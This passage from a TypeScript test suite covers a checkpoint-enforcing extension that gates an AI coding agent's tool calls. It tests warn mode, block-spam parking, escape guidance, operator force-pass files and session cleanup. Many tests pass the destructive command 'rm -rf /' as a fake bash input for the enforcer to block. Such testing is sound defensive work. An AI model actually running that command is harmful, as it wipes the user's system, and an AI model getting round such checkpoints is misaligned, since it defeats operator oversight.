    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined }, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      await handlers.tool_call!({ toolName: "bash", toolCallId: "w1", input: { command: "rm -rf /" } });
      equal(_stackForTest()[0]!.stepIndex, 1, "warn advances on first call regardless of tool");
      const skipped = auditEntries.filter((x) => x.event === "checkpoint_skipped_warn");
      equal(skipped.length, 1, "exactly ONE checkpoint_skipped_warn");
      equal(skipped[0]!.token_state, "none", "token_state recorded");
      ok(!auditEntries.some((x) => x.event === "warn_blocked" && x.tool === "bash"), "no warn_blocked for the advancing call");
      ok(!auditEntries.some((x) => x.event === "allowed"), "no allowed entry for the advancing call");
    });
  } finally { auditRelease(); }
});

await test("announceGate fires on checkpoint advance (next step gate announced)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      const steps = [
        makeStep({ name: "check", gate: "checkpoint", token_phase: "plan" }),
        makeStep({ name: "review", gate: "verifier" }),
      ];
      _pushSkillForTest("/repo/skills/ann/SKILL.md", steps, 0);
      _setRepoForTest(TEST_REPO); // #383 gate-mode binding: fresh token must bind to TEST_REPO
      writeToken(new Date().toISOString(), { phase: "plan" });
      captureStart();
      try {
        await handlers.tool_call!({ toolName: "read", toolCallId: "n1", input: { path: "x" } });
      } finally { captureStop(); }
      ok(logs.some((l) => l.includes("Checkpoint advanced")), "advance logged");
      ok(logs.some((l) => l.includes("🔒 Gate: verifier")), "announceGate fired for the next (verifier) step");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); _setRepoForTest(null); }
});

// ── #357 Task 12: full-skill warn E2E ──
section("full-skill warn E2E (harness + stack-walk owner advancement)");

await test("worker completes a multi-checkpoint skill end-to-end under warn (both checkpoints skip, skill completes, stack popped)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        const steps = [
          makeStep({ name: "check1", gate: "checkpoint", token_phase: "plan" }),
          makeStep({ name: "check2", gate: "checkpoint", token_phase: "implement" }),
        ];
        _pushSkillForTest("/repo/skills/warn-e2e/SKILL.md", steps, 0);
        await handlers.tool_call!({ toolName: "bash", toolCallId: "e1", input: { command: "echo work" } });
        equal(_stackForTest()[0]!.stepIndex, 1, "first checkpoint warn-advanced");
        await handlers.tool_call!({ toolName: "bash", toolCallId: "e2", input: { command: "echo more" } });
        equal(_stackForTest().length, 0, "skill completed — stack popped (all steps done)");
        const skips = auditEntries.filter((x) => x.event === "checkpoint_skipped_warn");
        equal(skips.length, 2, "both checkpoints audited with checkpoint_skipped_warn");
        equal(skips[0]!.step, "check1");
        equal(skips[1]!.step, "check2");
      },
    );
  } finally { auditRelease(); }
});

await test("warn-mode advance consumes a present force file (one-shot invariant under warn too)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest("test-repo");
    const forcePath = join(tmpDir("force-warn"), "force.json");
    writeFileSync(forcePath, JSON.stringify({ verdict: "CLEAR", phase: "plan", operator: "daniel", origin: "shell", repo: "test-repo", ts: new Date().toISOString() }));
    _setForceFileForTest(forcePath);
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
        await handlers.tool_call!({ toolName: "bash", toolCallId: "w1", input: { command: "rm -rf /" } });
        equal(_stackForTest()[0]!.stepIndex, 1, "warn advanced");
        ok(!existsSync(forcePath), "force file consumed on the warn advance (never passes a later same-phase gate)");
        const pass = auditEntries.filter((x) => x.event === "checkpoint_force_pass");
        // #383 (Task 3) FLIP: the warn-mode consume emits NO force_pass audit —
        // warn auto-advances without HONORING the file, so the operator's file
        // never actually drove the pass (the mode-qualified viaForce criterion).
        equal(pass.length, 0, "warn-mode consume emits NO checkpoint_force_pass (was: audited — flipped)");
      },
    );
  } finally { auditRelease(); _setForceFileForTest(null); _setRepoForTest(null); }
});

// ── #357 Task 8: park-only checkpoint recovery (j) ──
section("checkpoint recovery (j) — park-only");

function backdateCheckpoint(minutes: number): void {
  const stack = _stackForTest();
  if (stack.length > 0) stack[0]!.stepStartedAt = Date.now() - minutes * 60 * 1000;
}

await test("block-spam → park immediately at ≥3 consecutive blocked calls, frame survives", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      await handlers.tool_call!({ toolName: "bash", toolCallId: "b1", input: { command: "rm -rf /" } });
      await handlers.tool_call!({ toolName: "bash", toolCallId: "b2", input: { command: "rm -rf /" } });
      await handlers.tool_call!({ toolName: "bash", toolCallId: "b3", input: { command: "rm -rf /" } });
      const rec = auditEntries.filter((x) => x.event === "checkpoint_block_recovery");
      equal(rec.length, 1, "parked once");
      equal(_stackForTest().length, 1, "frame survives (state preserved)");
      equal(_stackForTest()[0]!.stepIndex, 0, "stepIndex preserved");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("one-shot suppression: 4th+ blocked calls do NOT re-park the same checkpoint", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      for (let i = 1; i <= 8; i++) {
        await handlers.tool_call!({ toolName: "bash", toolCallId: `s${i}`, input: { command: "rm -rf /" } });
      }
      const rec = auditEntries.filter((x) => x.event === "checkpoint_block_recovery");
      equal(rec.length, 1, "parked exactly once (one-shot per checkpoint)");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("wall-clock stall: backdated checkpoint parks on the next tool_call (reads reset the streak)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      // mixed spam: allowed read resets the streak, blocked bash never reaches 3
      await handlers.tool_call!({ toolName: "read", toolCallId: "r1", input: { path: "x" } });
      await handlers.tool_call!({ toolName: "bash", toolCallId: "m1", input: { command: "rm -rf /" } });
      await handlers.tool_call!({ toolName: "read", toolCallId: "r2", input: { path: "x" } });
      ok(!auditEntries.some((x) => x.event === "checkpoint_block_recovery"), "no park yet (streak reset by reads)");
      backdateCheckpoint(6); // > 5-min wall-clock threshold
      await handlers.tool_call!({ toolName: "bash", toolCallId: "m2", input: { command: "rm -rf /" } });
      const rec = auditEntries.filter((x) => x.event === "checkpoint_block_recovery");
      equal(rec.length, 1, "wall-clock park fired");
      ok((rec[0]!.reason as string).includes("wall-clock"), "reason is the wall-clock stall");
      equal(_stackForTest()[0]!.stepIndex, 0, "state preserved");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("auto-advance restarts the checkpoint stall clock (no spurious wall-clock park on first call at the checkpoint)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      const steps = [
        makeStep({ name: "a1", gate: "auto" }),
        makeStep({ name: "check", gate: "checkpoint", token_phase: "plan" }),
      ];
      _pushSkillForTest("/repo/skills/auto/SKILL.md", steps, 0);
      _stackForTest()[0]!.stepStartedAt = Date.now() - 6 * 60 * 1000; // stale clock from a long auto phase
      // reading ANOTHER skill's SKILL.md auto-advances the top past `a1` into `check`
      await handlers.tool_call!({ toolName: "read", toolCallId: "r1", input: { path: "/repo/skills/other/SKILL.md" } });
      equal(_stackForTest()[0]!.stepIndex, 1, "auto-advanced into the checkpoint");
      await handlers.tool_call!({ toolName: "read", toolCallId: "r2", input: { path: "x" } }); // first call AT the checkpoint
      ok(!auditEntries.some((x) => x.event === "checkpoint_block_recovery"), "no spurious wall-clock park — the clock restarted at checkpoint entry");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("timer-driven park: ZERO further events after the arming call → sequence timer parks an idle checkpoint", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      const before = timerCbs.length;
      await handlers.tool_call!({ toolName: "bash", toolCallId: "idle1", input: { command: "rm -rf /" } });
      equal(timerCbs.length, before + 1, "sequence timer armed");
      backdateCheckpoint(6); // stall > 5 min
      timerCbs[timerCbs.length - 1]!(); // fire — NO further events dispatched
      const rec = auditEntries.filter((x) => x.event === "checkpoint_block_recovery");
      equal(rec.length, 1, "idle checkpoint parked via the timer (timer-driven, not event-driven)");
      equal(_stackForTest().length, 1, "parked, never popped");
      equal(_stackForTest()[0]!.stepIndex, 0, "state preserved");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("timeout parks a checkpoint owner BELOW a sub-skill frame (owner via stack-walk, not top-only)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/owner/SKILL.md", checkpointSkillSteps(), 0); // owner at its checkpoint
      _pushSkillForTest("/repo/skills/sub/SKILL.md", [makeStep({ name: "sub" })], 0); // sub-skill ABOVE the owner
      _stackForTest()[0]!.stepStartedAt = Date.now() - 6 * 60 * 1000; // backdate the OWNER's clock
      handleSequenceTimeout(process.env, ["pi"]);
      const parks = auditEntries.filter((x) => x.event === "checkpoint_block_recovery");
      equal(parks.length, 1, "owner parked despite sitting below the top frame");
      equal(_stackForTest().length, 2, "stack preserved (park, never pop)");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("verifier-gate block-spam unaffected: no checkpoint recovery for verifier gates", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/review/SKILL.md", verifierSkillSteps(), 1); // verifier step
      for (let i = 1; i <= 5; i++) {
        await handlers.tool_call!({ toolName: "bash", toolCallId: `v${i}`, input: { command: "rm -rf /" } });
      }
      ok(!auditEntries.some((x) => x.event === "checkpoint_block_recovery"), "verifier spam never parks");
      equal(_stackForTest()[0]!.stepIndex, 1, "verifier step untouched");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("audit-volume bound: 1k blocked calls → blocked entries coalesced (bounded), NODE_ENV=test sink hygiene", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      for (let i = 0; i < 1000; i++) {
        await handlers.tool_call!({ toolName: "bash", toolCallId: `vol-${i}`, input: { command: "rm -rf /" } });
      }
      const blocked = auditEntries.filter((x) => x.event === "blocked");
      ok(blocked.length <= 21, `blocked entries bounded by the coalesce ceiling (got ${blocked.length})`);
      ok(blocked.length > 0, "signal preserved (ceiling not zero)");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

// ── #357 Task 9: reachable checkpoint guidance (e) — 3 states ──
section("checkpoint guidance (e) — 3 states + conformance");

await test("state 1 (no-ok token): names the CLEAR-able invocation + escape tools + end-your-turn fallback, no placeholders", async () => {
  await withEnv({ AGENT_INFRA_PATH: REPO_ROOT }, () => {
    const g = gateGuidance(checkpointStep()); // token_phase "plan", no token
    ok(g.length > 0, "non-empty");
    ok(g.includes("parallel_work_check.sh plan"), "names the interpolated invocation (resolved bin + phase)");
    ok(g.includes("read") && g.includes("loop_enforcer"), "names the escape tools");
    ok(g.includes("end your turn and report"), "end-your-turn fallback present");
    ok(!g.includes("$"), "no $VAR — the escape regex rejects $");
    ok(!g.includes("<phase>") && !g.includes("<phase") && !g.includes(">"), "no placeholder brackets — < > fail the escape");
  });
});

await test("state 1 conformance: the emitted invocation passes isCheckpointEscape and is the parent/main-checkout form", async () => {
  await withEnv({ AGENT_INFRA_PATH: REPO_ROOT }, () => {
    const g = gateGuidance(checkpointStep());
    const cmd = g.split("run `")[1]!.split("` until")[0]!;
    ok(isCheckpointEscape("bash", cmd), "emitted invocation passes the escape check (criterion 14)");
    ok(!cmd.includes("--repo"), "primary command omits --repo (the DEFER-guaranteed worktree form)");
    ok(!cmd.includes("$") && !cmd.includes("<") && !cmd.includes(">"), "no $VAR / <phase> in the command");
    ok(cmd.startsWith("/"), "absolute path-resolvable form");
  });
});

await test("state 2 (fresh-ok token): 'do NOT re-run the checker, proceed' — no invocation named", () => {
  try {
    _setRepoForTest(TEST_REPO); // #383 gate-mode binding: the fresh token must bind to TEST_REPO
    writeToken(new Date().toISOString(), { phase: "plan" });
    const g = gateGuidance(checkpointStep());
    ok(g.includes("do NOT re-run the checker"), "fresh-token variant");
    ok(!g.includes("parallel_work_check.sh plan"), "no checker instruction that would clobber the token");
  } finally { _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("state 2 viaForce (P3-4): operator force-pass named, no 'fresh token' premise, no no-board-skip mislabel", () => {
  try {
    _setRepoForTest("test-repo");
    const d = tmpDir("guidance-viaforce");
    const p = join(d, "force.json");
    writeFileSync(p, JSON.stringify({ verdict: "CLEAR", phase: "plan", operator: "daniel", origin: "shell", repo: "test-repo", ts: new Date().toISOString() }));
    _setForceFileForTest(p);
    writeToken(new Date(Date.now() - 11 * 60 * 1000).toISOString(), { phase: "plan", repo: "test-repo", mode: "no-board-skip" }); // STALE no-board token
    const g = gateGuidance(checkpointStep()); // plan checkpoint, gate mode
    ok(g.includes("operator force-pass"), "force-driven pass named as operator force-pass");
    ok(!g.includes("do NOT re-run the checker"), "no stale fresh-token premise on a force-driven pass (a re-run would succeed)");
    ok(!g.includes("no-board-skip token"), "no-board-skip note gated on !viaForce (a force advance never consumed a skip token)");
  } finally { _setForceFileForTest(null); _setTokenFileForTest(null); _setRepoForTest(null); }
});

await test("state 3 (missing token_phase): unpassable — contact operator, no invocation named", () => {
  const g = gateGuidance(makeStep({ name: "check", gate: "checkpoint", token_phase: "" }));
  ok(g.includes("unpassable"), "fail-closed variant");
  ok(g.includes("contact the operator"), "operator guidance");
  ok(!g.includes("parallel_work_check.sh"), "no invocation (empty phase would produce a no-arg command the escape rejects)");
});

await test("warn-mode variant: 'auto-advancing past checkpoint (audit-only)' — no checker run instruction", () => {
  const g = gateGuidance(checkpointStep(), "warn");
  ok(g.includes("auto-advancing"), "warn-aware guidance");
  ok(!g.includes("parallel_work_check.sh plan"), "no run-the-checker instruction in warn mode (wasted run + token churn)");
});

await test("blocked checkpoint entries carry allowed + hint naming the escape (guidance reachable)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv({ ...GATE_ENV, AGENT_INFRA_PATH: REPO_ROOT }, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      await handlers.tool_call!({ toolName: "bash", toolCallId: "g1", input: { command: "rm -rf /" } });
      const e = auditEntries.find((x) => x.event === "blocked");
      ok(e, "blocked entry written");
      ok(typeof e!.hint === "string" && (e!.hint as string).length > 0, "hint non-empty (was '' before the fix)");
      ok((e!.hint as string).includes("parallel_work_check.sh plan"), "hint names the CLEAR-able invocation");
      ok(Array.isArray(e!.allowed) && (e!.allowed as string[]).includes("read"), "allowed includes the escape tools");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("PARALLEL_CHECK_TOKEN_FILE env active: guidance still emits an escape-conformant command (env-consistency)", async () => {
  const d = tmpDir("guidance");
  const p = join(d, "token.json");
  await withEnv({ PARALLEL_CHECK_TOKEN_FILE: p, AGENT_INFRA_PATH: REPO_ROOT }, () => {
    const g = gateGuidance(checkpointStep());
    const cmd = g.split("run `")[1]!.split("` until")[0]!;
    ok(isCheckpointEscape("bash", cmd), "command stays escape-conformant with the env override active");
    ok(!cmd.includes("env "), "no env interpolation into the command (PARALLEL_CHECK_TOKEN_FILE is NOT in the escape allowlist)");
    // the checker inherits the session env (which has the override) — both sides
    // honor PARALLEL_CHECK_TOKEN_FILE, so the guidance's command writes where the
    // enforcer reads.
  });
});

// ── #357 Task 10: operator force-pass (h) ──
section("operator force-pass (h)");

let lastForcePath = "";
function writeForceFile(obj: unknown): void {
  const d = tmpDir("force");
  const p = join(d, "force.json");
  writeFileSync(p, JSON.stringify(obj));
  _setForceFileForTest(p);
  lastForcePath = p;
}
function forceFilePath(): string {
  return lastForcePath;
}

const FORCE_GOOD = {
  verdict: "CLEAR",
  phase: "plan",
  operator: "daniel",
  origin: "shell",
  repo: "test-repo",
  ts: new Date().toISOString(),
};

await test("force pass (phase match + repo match) → checkpoint advances, checkpoint_force_pass event, file consumed (one-shot)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest("test-repo");
    writeForceFile(FORCE_GOOD);
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      const res = await handlers.tool_call!({ toolName: "read", toolCallId: "f1", input: { path: "x" } });
      ok(!res || !res.block, "force-driven advance not blocked");
      equal(_stackForTest()[0]!.stepIndex, 1, "advanced past the checkpoint");
      const pass = auditEntries.filter((x) => x.event === "checkpoint_force_pass");
      equal(pass.length, 1, "checkpoint_force_pass event emitted");
      equal(pass[0]!.operator, "daniel", "operator recorded");
      ok(!existsSync(forceFilePath()), "force file consumed (deleted) — one-shot per checkpoint");
    });
  } finally { auditRelease(); _setForceFileForTest(null); _setRepoForTest(null); }
});

await test("force wrong-phase → block (a plan force never passes the implement checkpoint)", async () => {
  _resetStateForTest();
  try {
    _setRepoForTest("test-repo");
    writeForceFile({ ...FORCE_GOOD, phase: "implement" });
    const r = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "plan" }));
    ok(!r.ok, "wrong-phase force blocked");
    ok(r.reason.includes("exists but is rejected"), "reason names the rejected force file (no silent strand)");
    ok(r.reason.includes('phase "implement" ≠ "plan"'), "reason names the phase mismatch");
  } finally { _setForceFileForTest(null); _setRepoForTest(null); }
});

await test("force repo-mismatch → block (a force written in repo A never passes repo B)", async () => {
  _resetStateForTest();
  try {
    _setRepoForTest("test-repo");
    writeForceFile({ ...FORCE_GOOD, repo: "other-repo" });
    const r = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "plan" }));
    ok(!r.ok, "repo-mismatch force blocked");
    ok(r.reason.includes('repo "other-repo" ≠ "test-repo"'), "reason names the repo mismatch");
  } finally { _setForceFileForTest(null); _setRepoForTest(null); }
});

await test("P3-2 (FINAL senior): credential-bearing force-file repo → sanitized comparison passes; divergent repo still rejected", async () => {
  // Hand-written force file whose repo was copied RAW from `git remote get-url
  // origin` on a token-auth checkout (https://user:pass@host/…) — currentRepo()
  // sanitizes, so the old raw `f.repo === repoNow` mismatched → rejected.
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest("https://host/org/repo.git");
    writeForceFile({ ...FORCE_GOOD, repo: "https://user:pass@host/org/repo.git" });
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/p32/SKILL.md", checkpointSkillSteps(), 0);
      const res = await handlers.tool_call!({ toolName: "read", toolCallId: "p32a", input: { path: "x" } });
      ok(!res || !res.block, "credential-bearing force repo + sanitized binding → comparison passes");
      equal(_stackForTest()[0]!.stepIndex, 1, "advanced past the checkpoint");
      const pass = auditEntries.filter((x) => x.event === "checkpoint_force_pass");
      equal(pass.length, 1, "checkpoint_force_pass audited");
      equal(pass[0]!.repo, "https://host/org/repo.git", "audit repo field is the SANITIZED form (no credentials leak)");
      ok(!existsSync(forceFilePath()), "force file consumed (one-shot)");
    });
  } finally { auditRelease(); _setForceFileForTest(null); _setRepoForTest(null); }
  // divergent credential-bearing force repo → STILL rejected (binding intact)
  _resetStateForTest();
  try {
    _setRepoForTest("https://host/org/repo.git");
    writeForceFile({ ...FORCE_GOOD, repo: "https://user:pass@other.example/org/repo.git" });
    const r = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "plan" }));
    ok(!r.ok, "divergent credential-bearing force repo still BLOCKs");
    ok(r.reason.includes("exists but is rejected"), "reason names the rejected force file");
  } finally { _setForceFileForTest(null); _setRepoForTest(null); }
});

await test("force TTL: >60 min stale force → block (operator TTL re-checked per call)", async () => {
  _resetStateForTest();
  try {
    _setRepoForTest("test-repo");
    writeForceFile({ ...FORCE_GOOD, ts: new Date(Date.now() - 61 * 60 * 1000).toISOString() });
    ok(!checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "plan" })).ok);
  } finally { _setForceFileForTest(null); _setRepoForTest(null); }
});

await test("force future-ts → rejected (a clock-skewed ts must not grant an infinite operator TTL)", async () => {
  _resetStateForTest();
  try {
    _setRepoForTest("test-repo");
    writeForceFile({ ...FORCE_GOOD, ts: new Date(Date.now() + 5 * 60 * 1000).toISOString() });
    const r = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "plan" }));
    ok(!r.ok, "future-ts force blocked");
    ok(r.reason.includes("future ts"), "reason names the future-ts rejection");
  } finally { _setForceFileForTest(null); _setRepoForTest(null); }
});

await test("malformed force file (truncated / {} / missing fields / NaN ts) → fail-closed block, reason names the malformed file", async () => {
  _resetStateForTest();
  const cases: Array<{ label: string; obj: unknown }> = [
    { label: "truncated JSON", obj: "{not json" },
    { label: "empty object", obj: {} },
    { label: "missing operator", obj: { ...FORCE_GOOD, operator: undefined } },
    { label: "missing origin", obj: { ...FORCE_GOOD, origin: undefined } },
    { label: "missing repo", obj: { ...FORCE_GOOD, repo: undefined } },
    { label: "NaN ts", obj: { ...FORCE_GOOD, ts: "garbage" } },
  ];
  for (const c of cases) {
    try {
      _setRepoForTest("test-repo");
      writeForceFile(c.obj);
      const r = checkpointTokenOk(makeStep({ gate: "checkpoint", token_phase: "plan" }));
      ok(!r.ok, `${c.label} → fail-closed block`);
      ok(r.reason.includes("malformed"), `${c.label} → reason names the malformed force file`);
    } finally { _setForceFileForTest(null); }
  }
});

await test("force-driven advance consumes the file on ANY call outcome (one-shot invariant)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    _setRepoForTest("test-repo");
    // back-to-back SAME-phase checkpoints — the exact hazard class: a leftover
    // file could pass the adjacent checkpoint if consumption lagged the advance.
    const pair = [
      makeStep({ name: "check1", gate: "checkpoint", token_phase: "plan" }),
      makeStep({ name: "check2", gate: "checkpoint", token_phase: "plan" }),
    ];
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/pair/SKILL.md", pair, 0);
      // (a) non-escape call at the force-driven advance → BLOCKED, but the
      // force file is consumed BEFORE the block-return (consume-before-block).
      writeForceFile(FORCE_GOOD);
      const blocked = await handlers.tool_call!({ toolName: "bash", toolCallId: "fc1", input: { command: "rm -rf /" } });
      ok(blocked && blocked.block, "non-escape call blocked at the force-driven advance");
      ok(!existsSync(forceFilePath()), "force file consumed despite the block");
      equal(_stackForTest()[0]!.stepIndex, 1, "advance happened before the block");
    });
    // (b) checker re-run at a SECOND force-driven advance → allowed as the escape
    // (the file is consumed first, so the checkpoint is no longer ok → escape),
    // but the file is STILL consumed — a fresh one is needed for check2.
    _resetStateForTest();
    _setRepoForTest("test-repo");
    const { pi: pi2, handlers: handlers2 } = fakePi();
    auditCapture();
    writeForceFile(FORCE_GOOD);
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi2 as any);
      _pushSkillForTest("/repo/skills/pair/SKILL.md", pair, 0);
      const res = await handlers2.tool_call!({ toolName: "bash", toolCallId: "fc2", input: { command: "parallel_work_check.sh plan" } });
      ok(!res || !res.block, "checker re-run allowed as the escape once the force file is consumed");
      ok(!existsSync(forceFilePath()), "force file consumed on the checker-re-run path too");
    });
  } finally { auditRelease(); _setForceFileForTest(null); _setRepoForTest(null); }
});

await test("session_start cleanup: a lingering force file is unlinked at session start", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  try {
    writeForceFile(FORCE_GOOD);
    ok(existsSync(forceFilePath()), "force file present before session_start");
    sequenceEnforcer(pi as any);
    await handlers.session_start!();
    ok(!existsSync(forceFilePath()), "session_start unlinked the lingering force file (documented hazard)");
  } finally { _setForceFileForTest(null); }
});

await test("session_start does NOT unlink on a mid-session reload (operator's file for the CURRENT session survives)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  try {
    writeForceFile(FORCE_GOOD);
    sequenceEnforcer(pi as any);
    await handlers.session_start!({ type: "session_start", reason: "reload" } as any);
    ok(existsSync(forceFilePath()), "reload leaves the operator's force-pass file in place");
  } finally { _setForceFileForTest(null); }
});

await test("session_start resets recovery state (a prior session's one-shot park does NOT suppress the next session's signal)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      // Session 1: 3 consecutive blocks → park (one-shot per checkpoint)
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      for (let i = 0; i < 3; i++) {
        await handlers.tool_call!({ toolName: "bash", toolCallId: `s1b${i}`, input: { command: "rm -rf /" } });
      }
      let parks = auditEntries.filter((x) => x.event === "checkpoint_block_recovery");
      equal(parks.length, 1, "session 1 parked once");
      // Session 2 begins — the park and the partial streak must be forgotten
      await handlers.session_start!();
      await handlers.session_shutdown!();
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      for (let i = 0; i < 3; i++) {
        await handlers.tool_call!({ toolName: "bash", toolCallId: `s2b${i}`, input: { command: "rm -rf /" } });
      }
      parks = auditEntries.filter((x) => x.event === "checkpoint_block_recovery");
      equal(parks.length, 2, "session 2 parks again — the one-shot suppression did NOT leak across sessions");
    });
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("session_start clears the armed sequence timer (a stale timer never fires into a new session)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
      await handlers.tool_call!({ toolName: "bash", toolCallId: "st1", input: { command: "rm -rf /" } }); // arms the 10-min timer
      ok(timerCbs.length >= 1, "timer armed by the tool_call");
      clearedTimers.length = 0;
      await handlers.session_start!();
      ok(clearedTimers.length >= 1, "session_start cleared the armed timer (cycle-2 Extension-safety)");
    });
  } finally { _setTokenFileForTest(null); }
});

// ── #380 review (P3, last deliberate gap): the modeFileWarn branch of the
// session_start argv-warn note. When a session resolves warn via argv-detected
// print (bare-shell `pi -p`, no PI_MODE env), the extension logs a console.warn
// telling the session-log reader the verifier-step allow-list is NOT enforced.
// Cycle-3/4 fix: a mode-file "warn" (the documented operator Change-Mode
// mechanism) counts as an EXPLICIT override — the note must NOT fire for a
// deliberate operator file. session_start calls resolveMode() with DEFAULT
// args (reads the REAL MODE_FILE), so these tests drive the file directly via
// withModeFile + withArgv (save/restore in finally; audit captured via sink).
const ARGV_WARN_NOTE = "warn default via argv-detected print";

await test("session_start: mode-file warn suppresses the argv-detected-print console.warn (explicit operator override wins)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  warnCaptureStart();
  try {
    await withModeFile("warn", async () => {
      await withArgv(["pi", "-p"], async () => {
        await withEnv(
          { AGENT_SEQUENCE_MODE: undefined, ELDATO_SEQUENCE_MODE: undefined, PI_ENFORCER_MODE: undefined, PI_MODE: undefined, AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
          async () => {
            sequenceEnforcer(pi as any);
            await handlers.session_start!();
            ok(!warns.some((w) => w.includes(ARGV_WARN_NOTE)),
              "mode-file warn is an explicit override — the argv-default misdiagnosis note must NOT fire");
            const startup = auditEntries.find((x) => x.event === "startup");
            ok(startup && startup.mode === "warn", "startup audited as warn (mode file drives the mode)");
          },
        );
      });
    });
  } finally { warnCaptureStop(); auditRelease(); }
});

await test("session_start CONTROL: NO mode file + bare-shell pi -p → the argv-detected-print console.warn DOES fire (non-vacuous)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  warnCaptureStart();
  try {
    await withModeFile(null, async () => {
      await withArgv(["pi", "-p"], async () => {
        await withEnv(
          { AGENT_SEQUENCE_MODE: undefined, ELDATO_SEQUENCE_MODE: undefined, PI_ENFORCER_MODE: undefined, PI_MODE: undefined, AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
          async () => {
            sequenceEnforcer(pi as any);
            await handlers.session_start!();
            const fired = warns.filter((w) => w.includes(ARGV_WARN_NOTE));
